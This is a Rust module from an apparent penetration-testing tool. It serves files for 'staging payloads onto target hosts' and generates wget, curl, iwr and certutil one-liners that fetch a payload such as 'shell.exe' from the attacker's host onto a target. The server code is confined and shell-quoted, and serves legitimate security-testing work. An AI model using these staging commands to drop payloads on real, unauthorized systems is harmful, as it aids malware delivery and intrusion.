//! A minimal HTTP file server for staging payloads onto target hosts, plus
//! generation of matching download one-liners. The server binds to LHOST only
//! (never 0.0.0.0) and refuses to serve anything outside the chosen directory.

use crate::quote::sq;
use anyhow::{bail, Context, Result};
use std::io::{BufRead, BufReader, Write};
use std::net::{Ipv4Addr, SocketAddr, TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::thread::JoinHandle;
use std::time::Duration;

pub struct ServerHandle {
    pub id: u32,
    pub root: PathBuf,
    pub addr: SocketAddr,
    stop: Arc<AtomicBool>,
    thread: Option<JoinHandle<()>>,
}

impl ServerHandle {
    pub fn stop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(t) = self.thread.take() {
            let _ = t.join();
        }
    }
}

/// Registry of servers running inside this process (the REPL).
#[derive(Default)]
pub struct ServerRegistry {
    next_id: u32,
    pub servers: Vec<ServerHandle>,
}

impl ServerRegistry {
    pub fn add(&mut self, mut h: ServerHandle) -> u32 {
        self.next_id += 1;
        h.id = self.next_id;
        let id = h.id;
        self.servers.push(h);
        id
    }

    pub fn remove(&mut self, id: u32) -> bool {
        if let Some(pos) = self.servers.iter().position(|s| s.id == id) {
            let mut h = self.servers.remove(pos);
            h.stop();
            true
        } else {
            false
        }
    }
}

/// Start serving `root` on `lhost` at an OS-chosen free port, in a background
/// thread. `root` is canonicalised; requests are confined to it.
pub fn start(root: &Path, lhost: Ipv4Addr) -> Result<ServerHandle> {
    let root = root
        .canonicalize()
        .with_context(|| format!("resolving directory {}", root.display()))?;
    if !root.is_dir() {
        bail!("{} is not a directory", root.display());
    }
    // Port 0 -> the OS hands us a free port; bound to LHOST only.
    let listener = TcpListener::bind(SocketAddr::from((lhost, 0)))
        .with_context(|| format!("binding {lhost}:0 (is LHOST up?)"))?;
    listener.set_nonblocking(true)?;
    let addr = listener.local_addr()?;

    let stop = Arc::new(AtomicBool::new(false));
    let stop_thread = Arc::clone(&stop);
    let root_thread = root.clone();
    let thread = std::thread::spawn(move || {
        serve_loop(listener, root_thread, stop_thread);
    });

    Ok(ServerHandle {
        id: 0,
        root,
        addr,
        stop,
        thread: Some(thread),
    })
}

fn serve_loop(listener: TcpListener, root: PathBuf, stop: Arc<AtomicBool>) {
    while !stop.load(Ordering::SeqCst) {
        match listener.accept() {
            Ok((stream, _peer)) => {
                let root = root.clone();
                std::thread::spawn(move || {
                    let _ = handle_conn(stream, &root);
                });
            }
            Err(ref e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                std::thread::sleep(Duration::from_millis(150));
            }
            Err(_) => break,
        }
    }
}

fn handle_conn(stream: TcpStream, root: &Path) -> Result<()> {
    stream.set_read_timeout(Some(Duration::from_secs(10)))?;
    let mut reader = BufReader::new(stream.try_clone()?);
    let mut request_line = String::new();
    reader.read_line(&mut request_line)?;
    // Drain the rest of the headers.
    let mut header = String::new();
    loop {
        header.clear();
        let n = reader.read_line(&mut header)?;
        if n == 0 || header == "\r\n" || header == "\n" {
            break;
        }
    }

    let mut parts = request_line.split_whitespace();
    let method = parts.next().unwrap_or("");
    let raw_path = parts.next().unwrap_or("/");
    let mut stream = stream;

    if method != "GET" {
        return write_status(&mut stream, 405, "Method Not Allowed", b"method not allowed");
    }

    let decoded = url_decode(raw_path.split('?').next().unwrap_or("/"));
    match resolve(root, &decoded) {
        Some(path) => match std::fs::read(&path) {
            Ok(body) => {
                let header = format!(
                    "HTTP/1.0 200 OK\r\nContent-Length: {}\r\nContent-Type: application/octet-stream\r\nConnection: close\r\n\r\n",
                    body.len()
                );
                stream.write_all(header.as_bytes())?;
                stream.write_all(&body)?;
                Ok(())
            }
            Err(_) => write_status(&mut stream, 404, "Not Found", b"not found"),
        },
        None => write_status(&mut stream, 403, "Forbidden", b"forbidden"),
    }
}

fn write_status(stream: &mut TcpStream, code: u16, reason: &str, body: &[u8]) -> Result<()> {
    let header = format!(
        "HTTP/1.0 {code} {reason}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        body.len()
    );
    stream.write_all(header.as_bytes())?;
    stream.write_all(body)?;
    Ok(())
}

/// Map a URL path to a file strictly inside `root`. Returns `None` for anything
/// that escapes the directory or is not a regular file.
fn resolve(root: &Path, url_path: &str) -> Option<PathBuf> {
    let rel = url_path.trim_start_matches('/');
    let candidate = root.join(rel);
    let real = candidate.canonicalize().ok()?;
    if !real.starts_with(root) || !real.is_file() {
        return None;
    }
    Some(real)
}

fn url_decode(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            let hi = (bytes[i + 1] as char).to_digit(16);
            let lo = (bytes[i + 2] as char).to_digit(16);
            if let (Some(h), Some(l)) = (hi, lo) {
                out.push((h * 16 + l) as u8);
                i += 3;
                continue;
            }
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// The four download one-liners for `file`, served from `addr`. Values are
/// shell-quoted so odd filenames stay safe.
pub fn download_commands(addr: SocketAddr, file: &str) -> Vec<(String, String)> {
    let ip = match addr.ip() {
        std::net::IpAddr::V4(v) => v.to_string(),
        std::net::IpAddr::V6(v) => format!("[{v}]"),
    };
    let port = addr.port();
    let url = format!("http://{ip}:{port}/{file}");
    let q = sq(&url);
    let qf = sq(file);
    vec![
        ("wget".into(), format!("wget {q} -O {qf}")),
        ("curl".into(), format!("curl {q} -o {qf}")),
        ("iwr".into(), format!("iwr -Uri {q} -OutFile {qf}")),
        (
            "certutil".into(),
            format!("certutil -urlcache -split -f {q} {qf}"),
        ),
    ]
}

/// Copy `text` to the X11 clipboard via xclip. Best-effort: returns an error if
/// xclip is missing or fails.
pub fn clipboard_copy(text: &str) -> Result<()> {
    let mut child = std::process::Command::new("xclip")
        .args(["-selection", "clipboard"])
        .stdin(std::process::Stdio::piped())
        .spawn()
        .context("launching xclip (install xclip?)")?;
    child
        .stdin
        .take()
        .context("xclip stdin")?
        .write_all(text.as_bytes())?;
    let status = child.wait()?;
    if !status.success() {
        bail!("xclip exited with {status}");
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn decode() {
        assert_eq!(url_decode("/a%20b"), "/a b");
        assert_eq!(url_decode("/plain"), "/plain");
    }

    #[test]
    fn commands_quote_url() {
        let addr: SocketAddr = "10.10.15.1:8000".parse().unwrap();
        let cmds = download_commands(addr, "shell.exe");
        assert!(cmds.iter().any(|(k, v)| k == "wget" && v.contains("'http://10.10.15.1:8000/shell.exe'")));
        assert_eq!(cmds.len(), 4);
    }
}
